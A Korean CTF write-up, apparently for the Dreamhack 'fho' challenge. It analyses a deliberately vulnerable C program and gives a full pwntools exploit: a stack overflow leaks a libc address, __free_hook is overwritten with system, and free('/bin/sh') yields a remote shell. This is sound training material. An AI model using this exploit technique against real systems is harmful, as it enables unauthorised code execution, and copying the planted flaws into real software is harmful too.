### 🍞 개념

---

Hook Overwrite 

#### 프로그램의 시작 흐름

```python
_start  →  __libc_start_main(libc 함수)  →  main()
```

`main`의 `ret` 주소에는 `libc` 내의 주소가 있음

#### `libc.start_main_ret`

유출한 ret 주소가 libc 안에서 몇 번째 offset인지 대신 계산해줌

```python
libc.address = leak - libc.libc_start_main_ret
```

### 🔎 코드 분석

---

```c
// Name: fho.c
// Compile: gcc -o fho fho.c

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
  char buf[0x30];
  unsigned long long *addr;
  unsigned long long value;

  setvbuf(stdin, 0, _IONBF, 0);
  setvbuf(stdout, 0, _IONBF, 0);

  puts("[1] Stack buffer overflow");
  printf("Buf: ");
  read(0, buf, 0x100);
  printf("Buf: %s\n", buf);

  puts("[2] Arbitary-Address-Write");
  printf("To write: ");
  scanf("%llu", &addr);
  printf("With: ");
  scanf("%llu", &value);
  printf("[%p] = %llu\n", addr, value);
  *addr = value;

  puts("[3] Arbitrary-Address-Free");
  printf("To free: ");
  scanf("%llu", &addr);
  free(addr);

  return 0;
}
```

```c
  puts("[1] Stack buffer overflow");
  printf("Buf: ");
  read(0, buf, 0x100);
  printf("Buf: %s\n", buf);
```

버퍼 오버플로우 가능

```c
  puts("[2] Arbitary-Address-Write");
  printf("To write: ");
  scanf("%llu", &addr);
  printf("With: ");
  scanf("%llu", &value);
  printf("[%p] = %llu\n", addr, value);
  *addr = value;
```

특정 주소에 값을 적을 수 있다

```c
  puts("[3] Arbitrary-Address-Free");
  printf("To free: ");
  scanf("%llu", &addr);
  free(addr);
```

뜬금없이 임의 주소에 대해 free를 할 수 있다

`free`가 있기 때문에 `__free_hook`을 이용해서 exploit 하는 문제임을 예상할 수 있다

<img width="398" height="310" alt="image" src="https://github.com/user-attachments/assets/7ed080d4-a6c5-4072-9c12-f1119cc88e02" />

카나리가 적용되어 있고 NX, PIE, Full RELRO 전부 적용되어있어서 까다로움

<img width="1364" height="1190" alt="image" src="https://github.com/user-attachments/assets/9092d3da-115d-4923-b255-80192b8fa9da" />

`rbp-0x40`에 buf 위치

<img width="1364" height="1190" alt="image" src="https://github.com/user-attachments/assets/b304254f-95ef-4d67-a92d-1cc873802756" />

`rbp-0x50`에 `addr`, `rbp-0x48`에 `value` 위치하는 것으로 추정

### 🗡️ 익스플로잇

---

`__free_hook`은 `libc`에 있기 때문에 `libc` leak이 필요하다

하지만 PIE도 적용되어 있고, Full RELRO 등등 ROP 가젯을 사용해서 이렇게 저렇게 유출하기에는 어려워보인다

RET에는 일반적으로 `libc_start_main_ret` 이라는 친구의 주소가 저장되어 있는데 이를 통해서 libc base를 구할 수 있다

RET의 주소를 출력하고 싶기 때문에 이를 이용해서 Stack Buffer Overflow를 일으키면 된다. 이 때 카나리 때문에 마음이 걸릴 수 있지만 free로 바로 쉘을 탈취하기 때문에 카나리 복구는 필요 없다

`buf`가 `rbp-0x40`에 위치하기 때문에

```python
# buffer overflow - libc base leak

payload = b'A'*0x48
p.recvuntil(b'Buf: ')
p.send(payload)
p.recvuntil(payload)
leak = u64(p.recvn(6).ljust(8, b'\x00'))  # saved rip = __libc_start_main_ret

libc_base = leak - libc.libc_start_main_return
```

구한 `libc_base`를 바탕으로 실제 주소들을 구하고, `address = value` 가 되도록 입력

```python
# free_hook overwrite
free_hook = libc_base + libc.symbols['__free_hook']
system = libc_base + libc.symbols['system']
binsh = libc_base + next(libc.search(b'/bin/sh'))

p.recvuntil(b'To write: ')
p.sendline(str(free_hook).encode())
p.recvuntil(b'With: ')
p.sendline(str(system).encode())
```

`scanf`이기 때문에 `sendline`을 사용해야 한다

```python
# free 호출
p.recvuntil(b'To free: ')
p.sendline(str(binsh).encode())

p.interactive()
```

`free` 호출 시 인자가 그대로 `hook`에도 넘어가기 때문에 `binsh`를 인자로 넘겨주면 됨

```python
from pwn import *

p = remote('host3.dreamhack.games', 10585)

libc = ELF("./libc-2.27.so")

# buffer overflow - libc base leak

payload = b'A'*0x48
p.recvuntil(b'Buf: ')
p.send(payload)
p.recvuntil(payload)
leak = u64(p.recvn(6).ljust(8, b'\x00'))  # saved rip = __libc_start_main_ret

libc_base = leak - libc.libc_start_main_return

# free_hook overwrite
free_hook = libc_base + libc.symbols['__free_hook']
system = libc_base + libc.symbols['system']
binsh = libc_base + next(libc.search(b'/bin/sh'))

p.recvuntil(b'To write: ')
p.sendline(str(free_hook).encode())
p.recvuntil(b'With: ')
p.sendline(str(system).encode())

# free 호출
p.recvuntil(b'To free: ')
p.sendline(str(binsh).encode())

p.interactive()
```
